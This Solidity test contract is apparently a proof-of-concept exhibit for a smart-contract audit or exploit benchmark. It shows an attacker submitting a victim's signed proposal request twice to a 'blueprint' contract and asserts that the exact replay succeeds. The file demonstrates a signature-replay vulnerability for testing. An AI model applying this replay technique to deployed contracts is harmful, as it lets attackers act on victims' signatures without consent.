// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_439_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address bob = vm.addr(pk);
        address attacker = address(0xCAFE);
        _victim(bob);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("replay-proposal-project");
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";
        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createProjectIDAndProposalRequestWithSig(bytes32,string,string,bytes)")),
            pid,
            rec,
            url,
            sig
        );
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(data);
        assertTrue(ok, "exact replay of proposal signature did not succeed");
    }
}
